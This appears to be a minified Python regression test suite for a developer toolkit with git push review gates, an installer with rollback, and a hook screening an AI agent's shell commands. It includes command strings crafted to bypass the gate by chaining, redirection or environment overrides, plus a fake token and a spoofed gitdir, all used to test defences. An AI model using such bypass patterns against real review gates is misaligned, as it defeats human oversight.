encoding='utf-8')","sys.exit(0)","",]),);bz=_run_t([str(REPO/"install.sh"),"--check-after"],dict(env,PATH=f"{fake_check_bin}:{env['PATH']}",WB_SIMULATE_CHECK_FAIL="1"));assert bz.returncode!=0;assert "Concurrent user edit" in(b/"vault"/"Open Threads.md").read_text();assert "user_xdg_v2" in(xdg_hooks/"pre-push").read_text();assert not(xdg_hooks/"pre-push.wb-chained.2").exists();env.pop("XDG_CONFIG_HOME",None);_inst_ok(env);j=b/".local/share/factorio-workbench"/"git-hooks";_stub(j/"pre-push","#!/bin/sh\necho user_custom_global_v1\n");_inst_ok(env);_stub(j/"pre-push","#!/bin/sh\necho user_custom_global_v2\n");_inst_ok(env);_run_ok([str(REPO/"install.sh"),"uninstall"],env,capture_output=True);assert "user_custom_global_v2" in(j/"pre-push").read_text();assert "user_custom_global_v1" in(j/"pre-push.wb-chained").read_text();(j/"pre-push").unlink();(j/"pre-push.wb-chained").unlink();_inst_ok(env);d=_lbin(b,"cross-review");k=_lbin(b,"wb-git-pre-push");ab=_lbin(b,"wb-verify");bi=_lbin(b,"wb-run");v=_lbin(b,"wb-rm-worktree");av=_lbin(b,"wb-archive-lab");n=_lbin(b,"wb-memory");an=_lbin(b,"wb-status");_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n");_stub(b/".local/bin"/"agy",AGY_STUB);aw=b/"new-origin.git";a=b/"code"/"r2repo";a.mkdir(parents=True);_run_ok([c,"init","-q","--bare","-b","main",str(aw)],env);_g(c,a,env,"init","-q","-b","main");_setup_repo_cfg(a,aw,env);(a/"x.rs").write_text("v1\n");_gac(a,env,"A",".");oid_a=subprocess.run([c,"-C",str(a),"rev-parse","HEAD"],capture_output=True,text=True,check=True).stdout.strip();(a/"x.rs").write_text("v2\n")
 _g(c,a,env,"commit","-am","B","-q");side_effect=b/"lfs-uploaded.flag";_stub(a/".git/hooks"/"pre-push",f"#!/bin/sh\ntouch {str(side_effect)!r}\nexit 0\n");_run_ok([d,"--kind","code","--goal","part","--repo",str(a),"--diff","HEAD~1..HEAD"],env,capture_output=True);a6=_run_t([c,"-C",str(a),"push","origin","main"],env);assert a6.returncode!=0;assert not side_effect.exists();_run_ok([d,"--kind","code","--goal","init","--repo",str(a),"--diff","EMPTY..HEAD"],env,capture_output=True);bj=_run_t([c,"-C",str(a),"push","-u","origin","main"],env);assert bj.returncode==0 and side_effect.exists();(a/"x.rs").write_text("v1\n");_g(c,a,env,"commit","-am","C-revert","-q");_run_ok([d,"--kind","code","--goal","rev","--repo",str(a),"--diff",f"{oid_a}..HEAD"],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;_run_ok([d,"--kind","code","--goal","rev-full","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);assert _rc0([c,"-C",str(a),"push","origin","main"],env);_g(c,a,env,"commit","--allow-empty","-q","-m","empty");_run_ok([d,"--kind","code","--goal","emp","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;sys.path.insert(0,str(REPO/"lib"));import wbvault;importlib.reload(wbvault);p_dir=b/"vault/Projects";ct=p_dir/"HistRace.md";bb="# HistRace\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n";ct.write_text(bb);bw,_=wbvault.compact_project(str(b/"vault"),"HistRace",_after_history_write_hook=lambda:(p_dir/"HistRace - History.md").write_text("# Tampered\n"),);assert bw==4 and ct.read_text()==bb;ac=b/"bare-hub.git";_run_ok([c,"clone","-q","--bare",str(a),str(ac)],env);o=b/"bare-linked-wt";_g(c,ac,env,"worktree","add","-q","-b","bfeat",str(o),"main");(o/"release").mkdir();(o/"release"/"only.tar.gz").write_bytes(b"UNIQUE_BARE_WT_ARCHIVE");bg=_run_t([v,str(o)],env);assert bg.returncode!=0 and o.is_dir();e=b/"other-dir"/"fix";ao=b/"second-dir"/"fix";e.parent.mkdir(parents=True);ao.parent.mkdir(parents=True);_g(c,a,env,"worktree","add","-q","-b","f1",str(e),"main");_g(c,ac,env,"worktree","add","-q","-b","f2",str(ao),"main");bc=b/".local/share/factorio-workbench/state"/"wt"/"cards.json";bc.parent.mkdir(parents=True,exist_ok=True);bc.write_text(json.dumps({"fix-a":{"path":str(e)},"fix-b":{"path":str(ao)}}));ax=_run_t([v,"fix"],env);assert ax.returncode==2 and "ambiguous" in ax.stderr.lower();ap=b/"png-sec-lab";ap.mkdir()
 (ap/"meta.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDRtEXtComment\x00ghp_"+(b"R"*30));assert _run_c([av,str(ap),str(b/"vault/Plans"/"png-out")],env).returncode==3;w=b/"fast-exit-launcher.py";gpid_f=b/"sigterm-ignorer.pid";_stub(w,NL.join(["#!/usr/bin/env python3","import signal, subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import signal, time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(30)'])",f"open({str(gpid_f)!r}, 'w').write(str(p.pid))","signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))","time.sleep(30)","",]),);b0=_run_t([bi,"bevy-lavapipe","--timeout","1","--",str(w)],env);assert b0.returncode==124;time.sleep(0.15);ig_pid=int(gpid_f.read_text().strip())
 try:os.kill(ig_pid,0);bp=Path(f"/proc/{ig_pid}/stat").read_text(encoding="utf-8",errors="replace");assert ") Z " in bp
 except ProcessLookupError:pass
 _g(c,a,env,"reset","-q","--hard","HEAD~1");(a/"m.bin").write_bytes(b"DATA");(a/"bad_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"m.bin","sha256":"1234"}]}));_gac(a,env,"bad sha","m.bin","bad_glb_manifest.json");bk=_run_t([ab,"--repo",str(a),"--deep"],env);assert bk.returncode!=0 and "malformed sha256" in bk.stderr;_run_ok([an],dict(env,WB_STATUS_BUDGET_MS="0"),capture_output=True);bd=_run_t([an],env);assert "MANIFEST GAP" in bd.stdout and "malformed sha256" in bd.stdout;ay=b/"v-orig.git";g=b/"vault";_run_ok([c,"init","-q","--bare","-b","main",str(ay)],env);_g(c,g,env,"init","-q","-b","main");_setup_repo_cfg(g,ay,env);_gac(g,env,"v1","-A");(g/"Log"/"2026-12-26.md").write_text("# 2026-12-26\n- a\n");_gac(g,env,"v2","-A");_g(c,g,env,"push","-q","-u","origin","main");_g(c,g,env,"reset","-q","--hard","HEAD~1");bq=_run_t([an],env);assert "1 behind" in bq.stdout;p1=subprocess.Popen([n,"add","Same Title Race","--body","BODY_PROC_ONE","--cwd",str(a)],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE);p2=subprocess.Popen([n,"add","Same Title Race","--body","BODY_PROC_TWO","--cwd",str(a)],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert p1.wait(timeout=10)==0 and p2.wait(timeout=10)==0;mem_dir=b/".local/share/factorio-workbench/memory";_r="\n".join(p.read_text()for p in mem_dir.glob("*.md")if p.name!="MEMORY.md");assert "BODY_PROC_ONE" in _r and "BODY_PROC_TWO" in _r;bo=(mem_dir/"MEMORY.md").read_text();assert bo.count("Same Title Race")==2;(a/"bad_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"m.bin","sha256":None}]}));(a/"ARCHIVE_MANIFEST.json").write_text(json.dumps({"files":["m.bin"],"assets":[]}));_gac(a,env,"null sha and empty archive assets","bad_glb_manifest.json","ARCHIVE_MANIFEST.json");aq=_run_t([ab,"--repo",str(a),"--deep"],env);assert aq.returncode!=0 and "malformed sha256" in aq.stderr and "ARCHIVE_MANIFEST.json" in aq.stderr;_g(c,a,env,"rm","-q","bad_glb_manifest.json","ARCHIVE_MANIFEST.json");_g(c,a,env,"commit","-q","-m","clean manifests");_g(c,str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");(a/"Cargo.lock").write_text("# lockfile v2\n");_gac(a,env,"lockfile update","Cargo.lock");_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Blocker\\n- Broken\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","contra","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;q=b/"r2-notes.md";q.write_text("notes\n");_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","bare-iss","--repo",str(a),"--diff","origin/main...HEAD","--round","2","--notes",str(q)],env,capture_output=True)
 assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\nLockfile clean.\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","lock-bad","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","lock-ok","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);assert _rc0([c,"-C",str(a),"push","origin","main"],env);bl=p_dir/"FenceHist.md";be=p_dir/"FenceHist - History.md";bl.write_text("# FenceHist\n## Next session (start here)\n- **2026-12-26 | Keep**\n- **2026-12-21 | Arch**\n");be.write_text("# FenceHist - History\n```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```\n## Archived Next-Session Blocks\n- **2026-12-19 | Prior**\n");bx,_=wbvault.compact_project(str(b/"vault"),"FenceHist");assert bx==0;ae=be.read_text();assert "```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```" in ae;assert "2026-12-21 | Arch" in ae;f=b/"sep-tx-home";f.mkdir();x=_env(f);x["CODEX_HOME"]=str(f/".codex");(f/".gitconfig").write_text("[user]\n\tname = U\n\temail = u@example.com\n");ar=f/"xdg-c";sep_xhooks=f/"xhooks";sep_xhooks.mkdir(parents=True);(ar/"git").mkdir(parents=True);(ar/"git"/"config").write_text(f"[core]\n\thooksPath = {sep_xhooks}\n");_stub(sep_xhooks/"pre-push","#!/bin/sh\necho xdg_kept\n");x["XDG_CONFIG_HOME"]=str(ar);assert _rc0([str(REPO/"install.sh")],dict(x,WB_INSTALL_TX_ID="sep-tx-10"));assert(f/".local/bin"/"wb-run").is_file();ah=_run_t([str(REPO/"install.sh"),"check"],dict(x,WB_INSTALL_TX_ID="sep-tx-10",WB_SIMULATE_CHECK_FAIL="1"));assert ah.returncode!=0 and "rolling back" in ah.stderr.lower();assert not(f/".local/bin"/"wb-run").exists();assert "xdg_kept" in(sep_xhooks/"pre-push").read_text();at=Path((e/".git").read_text().splitlines()[0].split("gitdir:",1)[1].strip());(e/"dist").mkdir(exist_ok=True)
 (e/"dist"/"pkg.tar.gz").write_bytes(b"PKG_IN_DUP");by=_run_t([v,str(e),"--preserve-dist",str(at/"saved")],env);assert by.returncode!=0 and e.is_dir();_w=b/"empty-lab";_w.mkdir();(_w/"scratch.tmp").write_bytes(b"excluded");assert _run_c([av,str(_w),str(b/"vault/Plans"/"emp-out")],env).returncode==2;(a/"Cargo.lock").write_text("# lockfile v3\n");_g(c,a,env,"commit","-am","lock v3","-q");_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","inc","--repo",str(a),"--diff","origin/main...HEAD","--round","2","--notes",str(q)],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0;bm=str(b/".local/share/factorio-workbench/hooks"/"review-gate.sh");_run_ok([d,"--reviewer","codex","--kind","plan","--goal","p","--file",str(q)],dict(env,CLAUDE_SESSION_ID="pr-s1"),capture_output=True);br=_run_t([bm],env,input=json.dumps({"session_id":"pr-s1","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}));assert "deny" in br.stdout;l=b/"vault/Plans"/"nested-code-repo";_t=b/"nested-vbare.git";l.mkdir(parents=True);_run_ok([c,"init","-q","--bare","-b","main",str(_t)],env);_g(c,l,env,"init","-q","-b","main");_setup_repo_cfg(l,_t,env);(l/"s.rs").write_text("fn main() {}\n");_gac(l,env,"nested",".");assert _run_c([c,"-C",str(l),"push","origin","main"],env).returncode!=0;bs=_run_t([bi,"bevy-lavapipe","--timeout","0.4","--",str(w)],env);assert bs.returncode==124
 for bt in("nan","inf","-1","0"):assert _run_c([bi,"bevy-lavapipe","--timeout",bt,"--",str(w)],env).returncode==2
 _l=b/"dist-collision-parent";s=_l/"dist";_l.mkdir(parents=True);_g(c,a,env,"worktree","add","-q","-b","dist-col",str(s),"main");(s/"dist").mkdir();(s/"dist"/"pkg.zip").write_bytes(b"COLLIDING_ZIP");bu=_run_t([v,str(s),"--preserve-dist",str(_l)],env);assert bu.returncode!=0 and(s/"dist"/"pkg.zip").is_file();h=b/"conc-edit-home";h.mkdir();y=_env(h);y["CODEX_HOME"]=str(h/".codex");y["WB_INSTALL_TX_ID"]="conc-tx-12";assert _rc0([str(REPO/"install.sh")],y);(h/".gitconfig").write_text((h/".gitconfig").read_text()+"[alias]\n\tst = status\n");a7=_run_t([str(REPO/"install.sh"),"check"],dict(y,WB_SIMULATE_CHECK_FAIL="1"));assert a7.returncode!=0;ai=(h/".gitconfig").read_text();assert "st = status" in ai and "hooksPath" not in ai;assert not(h/".local/bin"/"wb-run").exists()
 for a8 in("gh -Rowner/repo pr create --title t","gh pr create -Hfork:feat --title t"):bn=_run_t([bm],env,input=json.dumps({"session_id":"pr-s1","cwd":str(a),"tool_name":"Bash","tool_input":{"command":a8}}));assert "deny" in bn.stdout
 m=b/"aba-hooks";m.mkdir();_g(c,a,env,"config","core.hooksPath",str(m));_stub(m/"pre-push","#!/bin/sh\necho HOOK_A\n");_run_ok([k,"install","--repo",str(a)],env,capture_output=True);_stub(m/"pre-push","#!/bin/sh\necho HOOK_B\n");_run_ok([k,"install","--repo",str(a)],env,capture_output=True);_stub(m/"pre-push","#!/bin/sh\necho HOOK_A\n");_run_ok([k,"install","--repo",str(a)],env,capture_output=True);_run_ok([k,"uninstall","--repo",str(a)],env,capture_output=True);assert "HOOK_A" in(m/"pre-push").read_text();_g(c,a,env,"config","--unset","core.hooksPath");aj=_run_t([k,"uninstall","--repo",str(a)],env);assert aj.returncode==2 and "globally inherited" in aj.stderr;assert(b/".local/share/factorio-workbench"/"git-hooks"/"pre-push").is_file();af=b/"sym-cfg-home";(af/".gemini").mkdir(parents=True);a9=b/"external-user-notes.md";a9.write_text("# Untouched external notes\n");(af/".gemini"/"GEMINI.md").symlink_to(a9);ba=_run_t([str(REPO/"install.sh")],_env(af));assert ba.returncode!=0;assert a9.read_text()=="# Untouched external notes\n";az=b/"fifo_cand.png";os.mkfifo(az);ag=_run_t([d,"--kind","visual","--goal","fifo","--image",str(az)],env,timeout=5);assert ag.returncode==2 and "non-regular" in ag.stderr;(a/"Cargo.lock").write_text("# lockfile v4\n");_g(c,a,env,"commit","-am","lock v4","-q");_stub(b/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n- Real bug\\n### Blocker\\nNone\\n### Minor\\n- nit\\n'\n");_run_ok([d,"--reviewer","codex","--kind","code","--goal","dup-blk","--repo",str(a),"--diff","origin/main...HEAD","--round","2","--notes",str(q)],env,capture_output=True);assert _run_c([c,"-C",str(a),"push","origin","main"],env).returncode!=0
 for a0 in("git switch main && gh pr create --title t","GH_REPO=other/repo gh pr create --title t","cd /tmp; gh pr create --title t",):bv=_run_t([bm],env,input=json.dumps({"session_id":"pr-cmp","cwd":str(a),"tool_name":"Bash","tool_input":{"command":a0}}));assert "deny" in bv.stdout
 a1=str(b/".local/share/factorio-workbench"/"git-hooks");_g(c,a,env,"config","--local","core.hooksPath",a1);_z=_run_t([k,"uninstall","--repo",str(a)],env);assert _z.returncode==2 and "globally inherited" in _z.stderr;_g(c,a,env,"config","--local","--unset","core.hooksPath");au=_load_script("wbmemory_r3",REPO/"lib"/"wbmemory.py");_x=b/"spoof-wt";_x.mkdir();a2=_run_ok([c,"-C",str(a),"rev-parse","--git-common-dir"],env,capture_output=True,text=True).stdout.strip();fake_admin=Path(os.path.realpath(os.path.join(str(a),a2)))/"worktrees"/"nonexistent-spoof";fake_admin.mkdir(parents=True,exist_ok=True);(_x/".git").write_text(f"gitdir: {fake_admin}\n");assert au.fast_git_common_dir(_x)=="";import re;n=_lbin(b,"wb-memory");t=b/"code";t.mkdir(exist_ok=True);u=b/".claude/projects";_y=re.sub(r"[^A-Za-z0-9]","-",str(t.resolve()));(u/_y/"memory").mkdir(parents=True,exist_ok=True);(u/_y/"s.jsonl").write_text(json.dumps({"cwd":str(t.resolve())})+"\n");(u/_y/"memory"/"feedback_root_style.md").write_text("---\nname: Root workbench note\ndescription: Global style note\ntype: feedback\n---\nKeep answers terse.\n",);ak=_run_t([n,"import","--preview","--claude-dir",str(u),"--code-dir",str(t)],env);assert ak.returncode==0 and "--include-legacy-root-global" in ak.stdout;a3=_run_t([n,"import","--apply","--include-legacy-root-global","--claude-dir",str(u),"--code-dir",str(t)],env);assert a3.returncode==0;a4=(b/".local/share/factorio-workbench/memory"/"feedback_root_style.md").read_text();assert "scope: global" in a4;bh=_load_script("wbrun_r3",REPO/"bin"/"wb-run");a5=NL.join([f"warning: unused variable `x_{i}`\n  --> src/lib.rs:{i}:9" for i in range(1,180)]+["error[E0425]: cannot find value `missing_sym` in this scope","  --> src/main.rs:42:5"])
 kept_lines,_=bh.filter_cargo_output(a5);assert any("missing_sym" in ln for ln in kept_lines)
def test_r03_reg(tmp_path:Path):
 tp=tmp_path;import hashlib;import re;env=_ec(tp);real_git=REAL_GIT;(tp/".local/bin").mkdir(parents=True,exist_ok=True);(tp/".claude").mkdir(parents=True,exist_ok=True);(tp/".claude"/"CLAUDE.md").write_text("# Original Claude Notes\n");fake_cb=tp/"r3-check-bin";fake_cb.mkdir();_stub(fake_cb/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills terminal 1.0.0')","    sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    h = Path(os.environ['HOME'])","    (h / '.local' / 'bin' / 'user-concurrent-tool').write_text('#!/bin/sh\\necho hi\\n', encoding='utf-8')","    (h / '.claude' / 'CLAUDE.md').write_text('# Concurrent Claude Edit Mid-Install!\\n', encoding='utf-8')","sys.exit(0)","",]),)
 r_rb=_run_t([str(REPO/"install.sh"),"--check-after"],dict(env,PATH=f"{fake_cb}:{env['PATH']}",WB_SIMULATE_CHECK_FAIL="1"));assert r_rb.returncode!=0;assert(tp/".local/bin"/"user-concurrent-tool").is_file();assert "Concurrent Claude Edit Mid-Install!" in(tp/".claude"/"CLAUDE.md").read_text();assert not(tp/".local/bin"/"wb-run").exists();_inst_ok(env);cr=_lbin(tp,"cross-review");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");arch_bin=_lbin(tp,"wb-archive-lab");wbmem_bin=_lbin(tp,"wb-memory");vc_bin=_lbin(tp,"vault-compact");wbs_bin=_lbin(tp,"wb-status");bare=tp/"origin-r3.git";repo=tp/"code"/"proj-r3";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");wbmemory_mod=_load_script("wbmemory_r3_b1",REPO/"lib"/"wbmemory.py");_run_ok([wbmem_bin,"add","Secret Proj Note","--tags","cargo,rust","--body","PRIVATE_PROJ_SECRET_BODY","--cwd",str(repo)],env,capture_output=True);evil_wt=tp/"evil-checkout";evil_admin=tp/"evil-admin-outside-worktrees";evil_wt.mkdir();(evil_admin/"objects").mkdir(parents=True);(evil_admin/"HEAD").write_text("ref: refs/heads/main\n");(evil_wt/".git").write_text(f"gitdir: {evil_admin}\n");(evil_admin/"gitdir").write_text(f"{evil_wt/'.git'}\n");(evil_admin/"commondir").write_text(f"{(repo/'.git').resolve()}\n");assert wbmemory_mod.fast_git_common_dir(evil_wt)=="";inj_py=str(tp/".local/share/factorio-workbench/hooks"/"memory-inject.py");r_inj=_run_t(["python3",inj_py],env,input=json.dumps({"session_id":"s-evil","cwd":str(evil_wt),"prompt":"run cargo rust build"}));assert "PRIVATE_PROJ_SECRET_BODY" not in r_inj.stdout;_stub_cdx_ok(tp);_g(real_git,repo,env,"checkout","-q","-b","feat-pr");(repo/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");_g(real_git,repo,env,"commit","-am","feat v2","-q");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","pr-ok","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);rg_pos=_run_t([rg_sh],env,input=json.dumps({"session_id":"pr-pos","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title 'Fix A; B' --body \"Row 1 | Row 2\n> quote < tag\""},}));assert rg_pos.returncode==0 and rg_pos.stdout=="";other_clone=tp/"other-clone";_run_ok([real_git,"clone","-q",str(bare),str(other_clone)],env);_g(real_git,other_clone,env,"config","user.email","t@e.c");_g(real_git,other_clone,env,"config","user.name","T");_g(real_git,other_clone,env,"checkout","-q","-b","feat-pr");(other_clone/"unreviewed.rs").write_text("pub fn bad() {}\n")
 _gac(other_clone,env,"remote unreviewed",".");_g(real_git,str(other_clone),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","feat-pr")
 for denied_cmd in("gh pr create --title 'implicit divergent remote head'","gh pr create --head feat-pr --title 'explicit head'","gh pr create -H feat-pr --title 'short head'","gh pr create --head=feat-pr --title 'eq head'","gh 'pr' create --head feat-pr --title 'quoted subcommand'","git status && gh pr create --title 'compound'","gh pr create --title 'redir' > /tmp/pr.out","gh pr create --title 'in-redir' < /dev/null","GH_REPO=other/repo gh pr create --title 'env repo'",):rg_den=_run_t([rg_sh],env,input=json.dumps({"session_id":"pr-pos","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":denied_cmd}}));assert "deny" in(rg_den.stdout+rg_den.stderr).lower()or rg_den.returncode==2
 _g(real_git,repo,env,"checkout","-q","-b","feat-unrev","main");(repo/"lib.rs").write_text("pub fn v() -> i32 { 99 }\n");_g(real_git,repo,env,"commit","-am","unrev 99","-q");rg_qsub=_run_t([rg_sh],env,input=json.dumps({"session_id":"pr-unrev","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh 'pr' \"create\" --title t"}}));assert "deny" in(rg_qsub.stdout+rg_qsub.stderr).lower()or rg_qsub.returncode==2;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 wbverify_mod=_load_script("wbverify_r3",REPO/"lib"/"wbverify.py");cr_mod=_load_script("cr_r3",REPO/"bin"/"cross-review");_g(real_git,repo,env,"checkout","-q","main");good_bytes=b"VERIFIED_GOOD_ASSET\n";bad_bytes=b"CORRUPTED_OUTGOING_ASSET\n";good_sha=hashlib.sha256(good_bytes).hexdigest();(repo/"mesh.bin").write_bytes(bad_bytes);(repo/"SHA256SUMS").write_text(f"{good_sha}  mesh.bin\n");_gac(repo,env,"bad asset","mesh.bin","SHA256SUMS");bad_oid=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD:mesh.bin"],env,capture_output=True,text=True).stdout.strip();good_oid=_run_ok([real_git,"-C",str(repo),"hash-object","-w","--stdin"],env,input=good_bytes,capture_output=True).stdout.decode().strip();_g(real_git,repo,env,"replace",bad_oid,good_oid);res_rep=wbverify_mod.verify_committed_tree_manifests(str(repo),rev="HEAD",verify_hashes=True);assert not res_rep["ok"]and any("mismatch" in e.lower()for e in res_rep["errors"]);_lbl,cr_diff_body=cr_mod.read_diff(str(repo),"HEAD~1..HEAD");assert "CORRUPTED_OUTGOING_ASSET" in cr_diff_body;assert _run_c([real_git,"-C",str(repo),"push","origin","main"],dict(env,REVIEW_SKIP="test-replace")).returncode!=0;_g(real_git,repo,env,"reset","--hard","HEAD~1");(repo/"lib.rs").write_text("pub fn v() -> i32 { 3 }\n");_g(real_git,repo,env,"commit","-am","main ahead +1","-q");_g(real_git,repo,env,"checkout","-q","-b","feat-sync","origin/main");_push_seed(repo,env,"feat-sync");r_st_main=_run_t([wbs_bin],env);assert r_st_main.returncode==0;assert "main +1 ahead of origin/main" in r_st_main.stdout
 for bad_fname in("bad\\slash.png","C:drive.png"):bad_lab=tp/f"lab-{hashlib.md5(bad_fname.encode()).hexdigest()[:6]}";bad_lab.mkdir();(bad_lab/bad_fname).write_bytes(b"PNGDATA");r_bad_arch=_run_t([arch_bin,str(bad_lab),str(tp/"vault/Plans"/bad_lab.name)],env);assert r_bad_arch.returncode==2
 wbrun_mod=_load_script("wbrun_r3_bound",REPO/"bin"/"wb-run")
 for warn_lines_n in(138,139,140,141,200):lines=[f"warning: warn_{i}" for i in range(warn_lines_n)]+["error[E0425]: cannot find value `critical_sym` in this scope","  --> src/main.rs:42:5","   |","42 |     critical_sym();",];kept_b,_=wbrun_mod.filter_cargo_output(NL.join(lines));assert len(kept_b)<=wbrun_mod.MAX_PRINT_LINES;assert any("error[E0425]: cannot find value `critical_sym`" in x for x in kept_b);assert any("--> src/main.rs:42:5" in x for x in kept_b)
 ro_home=tp/"ro-preview-home";(ro_home/"vault/Projects").mkdir(parents=True);(ro_home/"vault/Projects"/"TopicA.md").write_text("# TopicA\n\n## Next session (start here)\n\n### 2026-12-26\n- new\n\n### 2026-12-20\n- old\n",);(ro_home/"code"/"demo").mkdir(parents=True);ro_env=_env(ro_home);_run_ok([real_git,"init","-q","-b","main",str(ro_home/"code"/"demo")],ro_env);ro_claude=ro_home/".claude/projects"/re.sub(r"[^A-Za-z0-9]","-",str((ro_home/"code"/"demo").resolve()))/"memory";ro_claude.mkdir(parents=True);(ro_claude.parent/"s.jsonl").write_text(json.dumps({"cwd":str((ro_home/"code"/"demo").resolve())})+"\n");(ro_claude/"note.md").write_text("---\nname: N\ntype: feedback\n---\nbody\n")
 def _tree_inventory(root:Path):return sorted(str(p.relative_to(root))for p in root.rglob("*"))
 before_ro=_tree_inventory(ro_home);r_prev_m=_run_t([str(REPO/"bin"/"wb-memory"),"import","--preview","--claude-dir",str(ro_home/".claude/projects"),"--code-dir",str(ro_home/"code")],ro_env);assert r_prev_m.returncode==0;r_prev_v=_run_t([str(REPO/"bin"/"vault-compact"),"TopicA","--dry-run"],ro_env);assert r_prev_v.returncode==0 and "[dry-run]" in r_prev_v.stdout;after_ro=_tree_inventory(ro_home);assert before_ro==after_ro
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  wbs_mod=_load_script("wbs_r3",REPO/"bin"/"wb-status");_g(real_git,repo,env,"pack-refs","--all");unreadable_sub=repo/".git"/"refs"/"heads"/"locked_ns";unreadable_sub.mkdir(parents=True,exist_ok=True);(unreadable_sub/"b").write_text("0"*40+"\n");os.chmod(unreadable_sub,0o000)
  try:assert wbs_mod._read_refs_pure_python(str((repo/".git").resolve()),{})is None
  finally:os.chmod(unreadable_sub,0o755);import shutil as _sh;_sh.rmtree(unreadable_sub)
def test_r04_reg(tmp_path:Path):
 tp=tmp_path;import base64;import hashlib;import shutil as _sh;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 a=_ec(tp);c=REAL_GIT;_inst_ok(a);cr=_lbin(tp,"cross-review");i=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");j=_lbin(tp,"wb-archive-lab");ad=_lbin(tp,"wb-memory");g=_lbin(tp,"wb-status");_s=_lbin(tp,"wb-git-pre-push");s=tp/"origin-r4.git";b=tp/"code"/"proj-r4";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(s,a);_run_ok([c,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,s,a);(b/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(b,a,"init",".");_push_seed(b,a,"main");_t=_load_script("wbverify_r4",REPO/"lib"/"wbverify.py");(b/"SHA256SUMS").write_text("a"*64+"  missing_asset.glb\n");_gac(b,a,"missing asset sums","SHA256SUMS");ag=_run_ok([c,"-C",str(b),"rev-parse","HEAD:SHA256SUMS"],a,capture_output=True,text=True).stdout.strip();ae=_run_ok([c,"-C",str(b),"hash-object","-w","--stdin"],a,input=b"",capture_output=True).stdout.decode().strip();_g(c,b,a,"replace",ag,ae);res_mrep=_t.verify_committed_tree_manifests(str(b),rev="HEAD",verify_hashes=True);assert not res_mrep["ok"]and any("missing_asset.glb" in e for e in res_mrep["errors"]);assert _run_c([c,"-C",str(b),"push","origin","main"],dict(a,REVIEW_SKIP="test-mrep")).returncode!=0;_g(c,b,a,"reset","--hard","HEAD~1");au=_load_script("install_r4",REPO/"install.py");d=tp/"fail-stage-home";(d/".agents/skills"/"cross-review").mkdir(parents=True);h=d/".agents/skills"/"cross-review"/"SKILL.md";h.write_text("# Custom User Skill v1\n");os.chmod(h,0o640);(d/".local/bin").mkdir(parents=True);k=tp/"ext-bin-target";k.write_text("#!/bin/sh\necho orig\n");(d/".local/bin"/"wb-status").symlink_to(k);(d/".codex").mkdir(parents=True);(d/".codex"/"AGENTS.md").write_text("# Custom Codex Preface\n");os.chmod(d/".codex"/"AGENTS.md",0o600)
